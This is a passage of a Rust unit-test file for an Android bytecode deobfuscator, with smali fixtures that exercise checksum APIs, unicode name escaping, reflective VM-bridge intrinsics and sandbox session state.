            //    from another package without IllegalAccessException.
            let m_invoke = find_method(
                p,
                "Ltest/r2/ReflectCaller;",
                "invokeInheritedOnPkgSub",
                "()Ljava/lang/String;",
            );
            let r_invoke = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_invoke, vec![])),
            );
            assert_eq!(
                r_invoke.response.status,
                EvalStatus::Returned,
                "{r_invoke:?}"
            );
            assert_eq!(
                wire_text(r_invoke.response.value.as_ref().unwrap()),
                "from-base"
            );

            // 4. Constructor.getModifiers() returns Modifier bits (public=1, private=2, protected=4).
            let m_ctor = find_method(
                p,
                "Ltest/r2/ReflectCaller;",
                "ctorModifiers",
                "()Ljava/lang/String;",
            );
            let r_ctor = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_ctor, vec![])),
            );
            assert_eq!(r_ctor.response.status, EvalStatus::Returned, "{r_ctor:?}");
            assert_eq!(wire_text(r_ctor.response.value.as_ref().unwrap()), "1,2,4");
        },
    )
    .expect("smali test ran");
}

const ZIP_API_SMALI: &str = r#".class public Ltest/ZipApi;
.super Ljava/lang/Object;

.method public static checksumUpdateBytes()J
    .registers 3
    new-instance v0, Ljava/util/zip/CRC32;
    invoke-direct {v0}, Ljava/util/zip/CRC32;-><init>()V
    const-string v1, "123456789"
    const-string v2, "UTF-8"
    invoke-virtual {v1, v2}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B
    move-result-object v1
    invoke-interface {v0, v1}, Ljava/util/zip/Checksum;->update([B)V
    invoke-interface {v0}, Ljava/util/zip/Checksum;->getValue()J
    move-result-wide v0
    return-wide v0
.end method

.method public static directCrcUpdateBytes()J
    .registers 3
    new-instance v0, Ljava/util/zip/CRC32;
    invoke-direct {v0}, Ljava/util/zip/CRC32;-><init>()V
    const-string v1, "123456789"
    const-string v2, "UTF-8"
    invoke-virtual {v1, v2}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/util/zip/CRC32;->update([B)V
    invoke-virtual {v0}, Ljava/util/zip/CRC32;->getValue()J
    move-result-wide v0
    return-wide v0
.end method

.method public static catchCrcOob()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/util/zip/CRC32;
    invoke-direct {v0}, Ljava/util/zip/CRC32;-><init>()V
    const/4 v1, 0x4
    new-array v1, v1, [B
    const/4 v2, 0x2
    const/4 v3, 0x5
    :try_start
    invoke-virtual {v0, v1, v2, v3}, Ljava/util/zip/CRC32;->update([BII)V
    :try_end
    .catch Ljava/lang/ArrayIndexOutOfBoundsException; {:try_start .. :try_end} :aioobe
    const-string v0, "no-throw"
    return-object v0
    :aioobe
    move-exception v0
    const-string v0, "caught-crc-aioobe"
    return-object v0
.end method

.method public static catchAdlerNegOff()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/util/zip/Adler32;
    invoke-direct {v0}, Ljava/util/zip/Adler32;-><init>()V
    const/4 v1, 0x4
    new-array v1, v1, [B
    const/4 v2, -0x1
    const/4 v3, 0x1
    :try_start
    invoke-virtual {v0, v1, v2, v3}, Ljava/util/zip/Adler32;->update([BII)V
    :try_end
    .catch Ljava/lang/ArrayIndexOutOfBoundsException; {:try_start .. :try_end} :aioobe
    const-string v0, "no-throw"
    return-object v0
    :aioobe
    move-exception v0
    const-string v0, "caught-adler-aioobe"
    return-object v0
.end method
"#;

#[test]
fn w11_minor8_checksum_api33_and_crc32_oob_aioobe() {
    with_smali(&[("ZipApi.smali", ZIP_API_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_iface = find_method(p, "Ltest/ZipApi;", "checksumUpdateBytes", "()J");
        let m_direct = find_method(p, "Ltest/ZipApi;", "directCrcUpdateBytes", "()J");
        let m_crc_oob = find_method(p, "Ltest/ZipApi;", "catchCrcOob", "()Ljava/lang/String;");
        let m_adler_oob = find_method(
            p,
            "Ltest/ZipApi;",
            "catchAdlerNegOff",
            "()Ljava/lang/String;",
        );

        // 1. Checksum.update([B)V refuses at min_sdk = 21 and folds at min_sdk = 33 (Sandbox).
        let rep_21 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_iface, vec![])).with_min_sdk(21),
        );
        assert_eq!(
            rep_21.response.status,
            EvalStatus::Refused,
            "Checksum.update([B)V must refuse at API 21: {rep_21:?}"
        );

        let rep_33 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_iface, vec![])).with_min_sdk(33),
        );
        assert_eq!(rep_33.response.status, EvalStatus::Returned, "{rep_33:?}");
        assert_eq!(rep_33.response.value, Some(WireValue::Long(0xCBF4_3926)));

        // Direct CRC32.update([B)V still folds at min_sdk = 21.
        let rep_direct_21 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_direct, vec![])).with_min_sdk(21),
        );
        assert_eq!(
            rep_direct_21.response.status,
            EvalStatus::Returned,
            "{rep_direct_21:?}"
        );
        assert_eq!(
            rep_direct_21.response.value,
            Some(WireValue::Long(0xCBF4_3926))
        );

        // Same API 33 check in PureFold.
        let facts = EvalFacts::new();
        let opts_21 = DeobfOptions {
            min_sdk: 21,
            ..DeobfOptions::default()
        };
        let mut ev_21 = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts_21,
            lift: &lift,
        });
        let pf_21 = ev_21.call(
            &RootCall {
                site: m_iface,
                kind: InvokeKind::Static,
                method: m_iface,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            pf_21.result.is_err(),
            "Checksum.update([B)V must refuse in PureFold at API 21: {pf_21:?}"
        );

        let opts_33 = DeobfOptions {
            min_sdk: 33,
            ..DeobfOptions::default()
        };
        let mut ev_33 = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts_33,
            lift: &lift,
        });
        let pf_33 = ev_33.call(
            &RootCall {
                site: m_iface,
                kind: InvokeKind::Static,
                method: m_iface,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        match pf_33.result {
            Ok(Returned::Value { value, .. }) => assert_eq!(value, WireValue::Long(0xCBF4_3926)),
            other => panic!("Checksum.update([B)V should fold at API 33: {other:?}"),
        }

        // 2. CRC32.update([BII)V and Adler32.update([BII)V OOB match catch(ArrayIndexOutOfBoundsException).
        for (m, expected) in [
            (m_crc_oob, "caught-crc-aioobe"),
            (m_adler_oob, "caught-adler-aioobe"),
        ] {
            let rep = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m, vec![])),
            );
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), expected);

            let pf = ev_21.call(
                &RootCall {
                    site: m,
                    kind: InvokeKind::Static,
                    method: m,
                    args: vec![],
                },
                &mut Fuel::new(200_000),
            );
            match pf.result {
                Ok(Returned::Value { value, .. }) => assert_eq!(wire_text(&value), expected),
                other => panic!("expected {expected} in PureFold, got {other:?}"),
            }
        }
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 11B-1: Unicode Escapes & Ldexrs/Vm; Sandbox Intrinsics
// =========================================================================

#[test]
fn w11b_unicode_escape_and_unescape_helpers() {
    // Plain ASCII and non-\u backslashes are left completely untouched.
    assert_eq!(
        unescape_java_unicode("plain_ascii_123").unwrap(),
        "plain_ascii_123"
    );
    assert_eq!(
        unescape_java_unicode(r"keep\n\t\\trailing\").unwrap(),
        r"keep\n\t\\trailing\"
    );

    // BMP escapes (Cyrillic, Greek, Arabic, mixed hex case).
    assert_eq!(unescape_java_unicode(r"\u0435ay").unwrap(), "\u{0435}ay");
    assert_eq!(unescape_java_unicode(r"\u03a4s").unwrap(), "\u{03a4}s");
    assert_eq!(unescape_java_unicode(r"\u03A4s").unwrap(), "\u{03a4}s");
    assert_eq!(
        unescape_java_unicode(r"Lpkg/\u0633;").unwrap(),
        "Lpkg/\u{0633};"
    );

    // UTF-16 surrogate pairs combine into a single supplementary scalar value.
    assert_eq!(
        unescape_java_unicode(r"hi_\ud83d\ude00_end").unwrap(),
        "hi_\u{1F600}_end"
    );
    assert_eq!(unescape_java_unicode(r"\uD835\uDC00").unwrap(), "\u{1D400}");

    // Malformed \u escapes fail cleanly with Err.
    for bad in [
        r"\u",
        r"\u1",
        r"\u12",
        r"\u123",
        r"\u123g",
        r"\uZZZZ",
        r"prefix\u04x5",
    ] {
        assert!(
            unescape_java_unicode(bad).is_err(),
            "expected Err for malformed escape {bad:?}"
        );
    }

    // Unpaired surrogates fail cleanly with Err.
    for bad in [
        r"\ud800",
        r"\ud83dX",
        r"\ud83d\u0041",
        r"\ud83d\ud800",
        r"\udc00",
        r"ok\udfff",
    ] {
        assert!(
            unescape_java_unicode(bad).is_err(),
            "expected Err for unpaired surrogate {bad:?}"
        );
    }

    // escape_non_ascii_unicode preserves printable ASCII (0x20..=0x7E) verbatim and encodes
    // control characters and non-ASCII characters via lowercase UTF-16 \uXXXX code units.
    assert_eq!(escape_non_ascii_unicode("Hello, ~! 09"), "Hello, ~! 09");
    assert_eq!(
        escape_non_ascii_unicode("\x00\n\r\t\x1f\x7f"),
        r"\u0000\u000a\u000d\u0009\u001f\u007f"
    );
    assert_eq!(escape_non_ascii_unicode("\u{0435}ay"), r"\u0435ay");
    assert_eq!(escape_non_ascii_unicode("\u{03a4}s"), r"\u03a4s");
    assert_eq!(escape_non_ascii_unicode("\u{1F600}"), r"\ud83d\ude00");

    // Round-trip across ASCII, control chars, Cyrillic, Greek, Arabic, and emoji.
    let mixed = "abc \n\t\u{0435}ay \u{03a4}s \u{0633} \u{1F600} ~";
    let escaped = escape_non_ascii_unicode(mixed);
    assert!(escaped.is_ascii());
    assert_eq!(unescape_java_unicode(&escaped).unwrap(), mixed);
}

const W11B_IFACE_SMALI: &str = ".class public interface abstract Lpkg/Iface;
.super Ljava/lang/Object;

.method public abstract greet(Ljava/lang/String;)Ljava/lang/String;
.end method
";

const W11B_VO_SMALI: &str = ".class public Lpkg/Vo;
.super Ljava/lang/Object;
.implements Lpkg/Iface;

.field public static short:[S
.field public static final SEED:I = 0x2a
.field private static \u{0633}:I
.field private label:Ljava/lang/String;
.field private count:I

.method static constructor <clinit>()V
    .registers 3
    const/4 v0, 0x3
    new-array v0, v0, [S
    const/4 v1, 0x0
    const/16 v2, 0xb
    aput-short v2, v0, v1
    const/4 v1, 0x1
    const/16 v2, 0x16
    aput-short v2, v0, v1
    const/4 v1, 0x2
    const/16 v2, 0x21
    aput-short v2, v0, v1
    sput-object v0, Lpkg/Vo;->short:[S
    const/4 v0, 0x7
    sput v0, Lpkg/Vo;->\u{0633}:I
    return-void
.end method

.method public constructor <init>(Ljava/lang/String;I)V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Lpkg/Vo;->label:Ljava/lang/String;
    iput p2, p0, Lpkg/Vo;->count:I
    return-void
.end method

.method public static \u{0435}ay()[B
    .registers 3
    const/4 v0, 0x3
    new-array v0, v0, [B
    const/4 v1, 0x0
    const/16 v2, 0x41
    aput-byte v2, v0, v1
    const/4 v1, 0x1
    const/16 v2, 0x42
    aput-byte v2, v0, v1
    const/4 v1, 0x2
    const/16 v2, 0x43
    aput-byte v2, v0, v1
    return-object v0
.end method

.method public static addNums(IJ)J
    .registers 5
    int-to-long v0, p0
    add-long/2addr v0, p1
    return-wide v0
.end method

.method private \u{03a4}s(Ljava/lang/String;)Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    iget-object v1, p0, Lpkg/Vo;->label:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, \":\"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget v2, p0, Lpkg/Vo;->count:I
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public greet(Ljava/lang/String;)Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, \"hi-\"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, \"-\"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget v1, p0, Lpkg/Vo;->count:I
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

const W11B_DRIVER_SMALI: &str = r#".class public Ltest/VmBridgeDriver;
.super Ljava/lang/Object;

.method public static exerciseAll()Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # 1. callStatic: Cyrillic method name via pure-ASCII \u0435ay + dotted class name + null varargs
    const-string v1, "pkg.Vo"
    const-string v2, "\\u0435ay"
    const-string v3, "()[B"
    const/4 v4, 0x0
    invoke-static {v1, v2, v3, v4}, Ldexrs/Vm;->callStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, [B
    new-instance v6, Ljava/lang/String;
    invoke-direct {v6, v5}, Ljava/lang/String;-><init>([B)V
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v6, "|"
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. callStatic with primitive boxing/unboxing: addNums(5, 100L) -> 105L
    const-string v1, "Lpkg/Vo;"
    const-string v2, "addNums"
    const-string v3, "(IJ)J"
    const/4 v4, 0x2
    new-array v4, v4, [Ljava/lang/Object;
    const/4 v5, 0x5
    invoke-static {v5}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v5
    const/4 v7, 0x0
    aput-object v5, v4, v7
    const-wide/16 v7, 0x64
    invoke-static {v7, v8}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;
    move-result-object v5
    const/4 v7, 0x1
    aput-object v5, v4, v7
    invoke-static {v1, v2, v3, v4}, Ldexrs/Vm;->callStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, Ljava/lang/Long;
    invoke-virtual {v5}, Ljava/lang/Long;->longValue()J
    move-result-wide v7
    invoke-virtual {v0, v7, v8}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 3. getStatic on keyword static field `short:[S` (initialized by <clinit>)
    const-string v1, "Lpkg/Vo;"
    const-string v2, "short"
    const-string v3, "[S"
    invoke-static {v1, v2, v3}, Ldexrs/Vm;->getStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, [S
    const/4 v5, 0x0
    aget-short v5, v4, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v5, ","
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const/4 v7, 0x2
    aget-short v7, v4, v7
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 4. setStatic on keyword field `short:[S` and read back
    const/4 v4, 0x2
    new-array v4, v4, [S
    const/4 v5, 0x0
    const/16 v7, 0x63
    aput-short v7, v4, v5
    const/4 v5, 0x1
    const/16 v7, 0x58
    aput-short v7, v4, v5
    const-string v1, "pkg.Vo"
    invoke-static {v1, v2, v3, v4}, Ldexrs/Vm;->setStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/Object;)V
    invoke-static {v1, v2, v3}, Ldexrs/Vm;->getStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, [S
    const/4 v5, 0x0
    aget-short v5, v4, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 5. getStatic on encoded constant SEED:I and Arabic static field \u0633:I, then setStatic \u0633
    const-string v2, "SEED"
    const-string v3, "I"
    invoke-static {v1, v2, v3}, Ldexrs/Vm;->getStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Ljava/lang/Integer;
    invoke-virtual {v4}, Ljava/lang/Integer;->intValue()I
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\\u0633"
    invoke-static {v1, v2, v3}, Ldexrs/Vm;->getStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Ljava/lang/Integer;
    invoke-virtual {v4}, Ljava/lang/Integer;->intValue()I
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/16 v4, 0x4d
    invoke-static {v4}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v4
    invoke-static {v1, v2, v3, v4}, Ldexrs/Vm;->setStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/Object;)V
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 6. newInstance: new pkg.Vo("init", 7)
    const-string v2, "(Ljava/lang/String;I)V"
    const/4 v3, 0x2
    new-array v3, v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    const-string v5, "init"
    aput-object v5, v3, v4
    const/4 v4, 0x1
    const/4 v5, 0x7
    invoke-static {v5}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v5
    aput-object v5, v3, v4
    invoke-static {v1, v2, v3}, Ldexrs/Vm;->newInstance(Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v4

    # 7. getField & setField on private instance fields `label` and `count`
    const-string v2, "count"
    const-string v3, "I"
    invoke-static {v4, v1, v2, v3}, Ldexrs/Vm;->getField(Ljava/lang/Object;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, Ljava/lang/Integer;
    invoke-virtual {v5}, Ljava/lang/Integer;->intValue()I
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v5, 0x2a
    invoke-static {v5}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v5
    invoke-static {v4, v1, v2, v3, v5}, Ldexrs/Vm;->setField(Ljava/lang/Object;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/Object;)V

    const-string v2, "label"
    const-string v3, "Ljava/lang/String;"
    const-string v5, "mut"
    invoke-static {v4, v1, v2, v3, v5}, Ldexrs/Vm;->setField(Ljava/lang/Object;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/Object;)V

    # 8. callDirect on private Greek method \u03a4s(String)String
    const-string v2, "\\u03a4s"
    const-string v3, "(Ljava/lang/String;)Ljava/lang/String;"
    const/4 v5, 0x1
    new-array v5, v5, [Ljava/lang/Object;
    const/4 v7, 0x0
    const-string v8, "ok"
    aput-object v8, v5, v7
    invoke-static {v4, v1, v2, v3, v5}, Ldexrs/Vm;->callDirect(Ljava/lang/Object;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v7
    check-cast v7, Ljava/lang/String;
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 9. callVirtual via interface Lpkg/Iface; -> dispatches to Lpkg/Vo;->greet
    const-string v1, "pkg.Iface"
    const-string v2, "greet"
    const-string v3, "(Ljava/lang/String;)Ljava/lang/String;"
    const/4 v5, 0x1
    new-array v5, v5, [Ljava/lang/Object;
    const/4 v7, 0x0
    const-string v8, "world"
    aput-object v8, v5, v7
    invoke-static {v4, v1, v2, v3, v5}, Ldexrs/Vm;->callVirtual(Ljava/lang/Object;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v7
    check-cast v7, Ljava/lang/String;
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static callMissing()Ljava/lang/Object;
    .registers 4
    const-string v0, "pkg.Vo"
    const-string v1, "doesNotExist"
    const-string v2, "()V"
    const/4 v3, 0x0
    invoke-static {v0, v1, v2, v3}, Ldexrs/Vm;->callStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method

.method public static callWrongArgType()Ljava/lang/Object;
    .registers 5
    const-string v0, "Lpkg/Vo;"
    const-string v1, "addNums"
    const-string v2, "(IJ)J"
    const/4 v3, 0x2
    new-array v3, v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    const-string v0, "not-an-int"
    aput-object v0, v3, v4
    const/4 v4, 0x1
    const-wide/16 v0, 0x1
    invoke-static {v0, v1}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;
    move-result-object v0
    aput-object v0, v3, v4
    const-string v0, "Lpkg/Vo;"
    const-string v1, "addNums"
    invoke-static {v0, v1, v2, v3}, Ldexrs/Vm;->callStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method

.method public static callCyrillicOnly()[B
    .registers 4
    const-string v0, "pkg.Vo"
    const-string v1, "\\u0435ay"
    const-string v2, "()[B"
    const/4 v3, 0x0
    invoke-static {v0, v1, v2, v3}, Ldexrs/Vm;->callStatic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    check-cast v0, [B
    return-object v0
.end method
"#;

#[test]
fn w11b_dexrs_vm_bridge_calls_unicode_methods_and_keyword_fields() {
    with_smali(
        &[
            ("Iface.smali", W11B_IFACE_SMALI),
            ("Vo.smali", W11B_VO_SMALI),
            ("VmBridgeDriver.smali", W11B_DRIVER_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            // 1. Full exercise of all 8 Ldexrs/Vm; intrinsics in Sandbox mode.
            let m_all = find_method(
                p,
                "Ltest/VmBridgeDriver;",
                "exerciseAll",
                "()Ljava/lang/String;",
            );
            let rep = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_all, vec![])),
            );
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "ABC|105|11,33|99|42|7|7|mut:42:ok|hi-world-42"
            );

            // Verify static mutations made through Ldexrs/Vm;->setStatic appear in mutated_statics.
            let mutated: HashMap<&str, &WireValue> = rep
                .response
                .mutated_statics
                .iter()
                .map(|c| (&*c.field, &c.value))
                .collect();
            assert_eq!(
                mutated.get("Lpkg/Vo;->short:[S"),
                Some(&&WireValue::Array(WireArray::Short(vec![99, 88])))
            );
            assert_eq!(
                mutated.get("Lpkg/Vo;->\u{0633}:I"),
                Some(&&WireValue::Int(77))
            );

            // 2. Missing method refuses cleanly.
            let m_missing = find_method(
                p,
                "Ltest/VmBridgeDriver;",
                "callMissing",
                "()Ljava/lang/Object;",
            );
            let rep_missing = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_missing, vec![])),
            );
            assert_eq!(rep_missing.response.status, EvalStatus::Refused);

            // 3. Mismatched primitive/reference argument type refuses cleanly.
            let m_bad = find_method(
                p,
                "Ltest/VmBridgeDriver;",
                "callWrongArgType",
                "()Ljava/lang/Object;",
            );
            let rep_bad = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_bad, vec![])),
            );
            assert_eq!(rep_bad.response.status, EvalStatus::Refused);

            // 4. Explicit --mock override on Ldexrs/Vm; takes precedence over the intrinsic.
            let m_cyr = find_method(p, "Ltest/VmBridgeDriver;", "callCyrillicOnly", "()[B");
            let mut req_mock = base_req(m_cyr, vec![]);
            req_mock.mocks.push(EvalMock {
                member: MemberRef::new(
                    "Ldexrs/Vm;",
                    "callStatic",
                    "(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/Object;",
                ),
                return_value: WireValue::Array(WireArray::Byte(vec![9, 8])),
            });
            let rep_mock =
                eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_mock));
            assert_eq!(
                rep_mock.response.status,
                EvalStatus::Returned,
                "{rep_mock:?}"
            );
            assert_eq!(
                rep_mock.response.value,
                Some(WireValue::Array(WireArray::Byte(vec![9, 8])))
            );
        },
    )
    .expect("smali test ran");
}

#[test]
fn w11b_dexrs_vm_bridge_refuses_in_pure_fold() {
    with_smali(
        &[
            ("Iface.smali", W11B_IFACE_SMALI),
            ("Vo.smali", W11B_VO_SMALI),
            ("VmBridgeDriver.smali", W11B_DRIVER_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let facts = EvalFacts::new();
            let opts = DeobfOptions::default();
            let mut ev = Evaluator::new(EvalCx {
                program: p,
                facts: &facts,
                opts: &opts,
                lift: &lift,
            });
            let m_cyr = find_method(p, "Ltest/VmBridgeDriver;", "callCyrillicOnly", "()[B");
            let pf = ev.call(
                &RootCall {
                    site: m_cyr,
                    kind: InvokeKind::Static,
                    method: m_cyr,
                    args: vec![],
                },
                &mut Fuel::new(200_000),
            );
            assert!(
                pf.result.is_err(),
                "Ldexrs/Vm; MUST NEVER fire under EvalMode::PureFold, got {:?}",
                pf.result
            );
        },
    )
    .expect("smali test ran");
}

// =========================================================================
// Wave 12A: SandboxSession, DeviceProfile, Android Models, JniBridgeHost
// =========================================================================

const W12A_SESSION_SMALI: &str = r#".class public Ltest/SessionState;
.super Ljava/lang/Object;

.field public static clinitRuns:I
.field public static counter:I

.method static constructor <clinit>()V
    .registers 2
    sget v0, Ltest/SessionState;->clinitRuns:I
    add-int/lit8 v0, v0, 0x1
    sput v0, Ltest/SessionState;->clinitRuns:I
    const/16 v0, 0xa
    sput v0, Ltest/SessionState;->counter:I
    return-void
.end method

.method public static bumpAndSave(Landroid/content/Context;Ljava/lang/String;)I
    .registers 5
    sget v0, Ltest/SessionState;->counter:I
    add-int/lit8 v0, v0, 0x5
    sput v0, Ltest/SessionState;->counter:I

    const-string v1, "app_prefs"
    const/4 v2, 0x0
    invoke-virtual {p0, v1, v2}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;
    move-result-object v1
    invoke-interface {v1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    const-string v2, "token"
    invoke-interface {v1, v2, p1}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    const-string v2, "count"
    invoke-interface {v1, v2, v0}, Landroid/content/SharedPreferences$Editor;->putInt(Ljava/lang/String;I)Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    invoke-interface {v1}, Landroid/content/SharedPreferences$Editor;->apply()V
    return v0
.end method

.method public static readBack(Landroid/content/Context;)Ljava/lang/String;
    .registers 5
    const-string v0, "app_prefs"
    const/4 v1, 0x0
    invoke-virtual {p0, v0, v1}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;
    move-result-object v0
    const-string v1, "token"
